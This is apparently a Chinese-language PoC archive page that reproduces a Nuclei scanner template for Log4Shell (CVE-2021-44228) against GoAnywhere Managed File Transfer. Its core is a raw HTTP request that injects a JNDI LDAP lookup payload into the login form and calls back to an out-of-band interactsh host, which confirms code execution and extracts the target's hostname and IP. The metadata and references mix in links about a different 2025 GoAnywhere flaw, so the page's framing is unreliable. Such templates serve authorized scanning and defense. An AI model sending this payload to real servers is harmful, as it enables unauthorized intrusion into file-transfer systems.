---
title: 'goanywhere-mft-log4j-rce: GoAnywhere Managed File Transfer - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: GoAnywhere Managed File Transfer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/goanywhere-mft-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/mySBRarYum4QrscbERReVRA_I5Sl_N0Pz_HamXpW4GdAnUP4x5IVJ5XK_zr2qRLrJSVBFexapsJmWMR2QZXaZCsM5dbrjzwZk6BebhD3nWpWLXSByJ2MYiaHIDAXHyamAtc1bhBwvk69As-2LyF8wJFt
references:
- https://www.fortra.com/security/advisories/product-security/fi-2025-012
- https://www.rapid7.com/blog/post/etr-cve-2025-10035-critical-unauthenticated-rce-in-goanywhere-mft/
- https://www.microsoft.com/en-us/security/blog/2025/10/06/investigating-active-exploitation-of-cve-2025-10035-goanywhere-managed-file-transfer-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2025-10035
- https://www.cisecurity.org/advisory/a-vulnerability-in-goanywhere-managed-file-transfer-mft-could-allow-for-command-injection_2025-088
- https://www.secpod.com/blog/from-license-to-root-critical-flaw-in-fortra-goanywhere-mft/
- https://pentest-tools.com/vulnerabilities-exploits/goanywhere-managed-file-transfer-remote-code-execution-apache-log4j_22832
- https://pro2col.com/apache-log4j-vulnerability-statement
- https://www.goanywhere.com/support/advisory/68x
- https://securityaffairs.com/182351/security/fortra-addressed-a-maximum-severity-flaw-in-goanywhere-mft-software.html
---

# goanywhere-mft-log4j-rce: GoAnywhere Managed File Transfer - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mySBRarYum4QrscbERReVRA_I5Sl_N0Pz_HamXpW4GdAnUP4x5IVJ5XK_zr2qRLrJSVBFexapsJmWMR2QZXaZCsM5dbrjzwZk6BebhD3nWpWLXSByJ2MYiaHIDAXHyamAtc1bhBwvk69As-2LyF8wJFt) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GoAnywhere Managed File Transfer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GoAnywhere Managed File Transfer is vulnerable to a remote command execution (RCE) issue via the included Apache Log4j.

## PoC

```yaml
id: goanywhere-mft-log4j-rce

info:
  name: GoAnywhere Managed File Transfer - Remote Code Execution (Apache Log4j)
  author: pussycat0x
  severity: critical
  description: GoAnywhere Managed File Transfer is vulnerable to a remote command execution (RCE) issue via the included Apache Log4j.
  reference:
    - https://www.goanywhere.com/cve-2021-44228-and-cve-2021-45046-goanywhere-mitigation-steps
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.html:"GoAnywhere Managed File Transfer"
  tags: cve,cve2021,jndi,log4j,rce,oast,goanywhere,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        GET /goanywhere/auth/Login.xhtml HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /goanywhere/auth/Login.xhtml HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{RootURL}}
        Referer: {{RootURL}}/goanywhere/auth/Login.xhtml

        formPanel%3AloginGrid%3Aname=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.name.{{interactsh-url}}}&formPanel%3AloginGrid%3Avalue_hinput=pass&formPanel%3AloginGrid%3Avalue={{view}}}&formPanel%3AloginGrid%3AloginButton=&loginForm_SUBMIT=1&javax.faces.ViewState={{view}}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        name: view
        group: 1
        regex:
          - 'javax\.faces\.ViewState:1" value="(.*)" autocomplete'
        internal: true
        part: body
# digest: 4a0a00473045022053b60a2ea5fe70e029c007b2372db7a869045f905c643a93112ea04a9524f7790221009a19cb1c0b8db4f23ecf48986c7b8ee16f2511495896c7863dc5c9b6470ff56f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_goanywhere-mft-log4j-rce-goanywhere-managed-file-transfer-remote-code-execution-apache-log.yaml`](../../pocs/2025/2025_goanywhere-mft-log4j-rce-goanywhere-managed-file-transfer-remote-code-execution-apache-log.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/goanywhere-mft-log4j-rce.yaml
- https://www.fortra.com/security/advisories/product-security/fi-2025-012
- https://www.rapid7.com/blog/post/etr-cve-2025-10035-critical-unauthenticated-rce-in-goanywhere-mft/
- https://www.microsoft.com/en-us/security/blog/2025/10/06/investigating-active-exploitation-of-cve-2025-10035-goanywhere-managed-file-transfer-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2025-10035
- https://www.cisecurity.org/advisory/a-vulnerability-in-goanywhere-managed-file-transfer-mft-could-allow-for-command-injection_2025-088
- https://www.secpod.com/blog/from-license-to-root-critical-flaw-in-fortra-goanywhere-mft/
- https://pentest-tools.com/vulnerabilities-exploits/goanywhere-managed-file-transfer-remote-code-execution-apache-log4j_22832
- https://pro2col.com/apache-log4j-vulnerability-statement
- https://www.goanywhere.com/support/advisory/68x
- https://securityaffairs.com/182351/security/fortra-addressed-a-maximum-severity-flaw-in-goanywhere-mft-software.html
